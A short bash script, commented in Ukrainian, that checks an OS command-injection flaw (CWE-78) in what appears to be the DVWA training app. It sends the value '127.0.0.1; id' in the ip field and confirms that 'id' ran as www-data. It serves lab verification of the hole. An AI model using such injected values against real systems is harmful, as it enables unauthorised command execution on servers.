#!/usr/bin/env bash
# V-01 CWE-78: ін'єкція команд ОС, рівень low (без фільтрації).
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
login "$JAR"; set_level "$JAR" low
PAYLOAD='127.0.0.1; id'
echo "[V-01] POST /vulnerabilities/exec/  ip='$PAYLOAD'  (security=low)"
RESP=$(curl -s -b "$JAR" --data-urlencode "ip=$PAYLOAD" --data-urlencode "Submit=Submit" "$BASE/vulnerabilities/exec/")
echo "$RESP" | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g'
if echo "$RESP" | grep -q 'uid=33(www-data)'; then echo "[V-01] ПІДТВЕРДЖЕНО: виконано id від www-data"; else echo "[V-01] не відтворено (ймовірно, виправлено)"; exit 1; fi
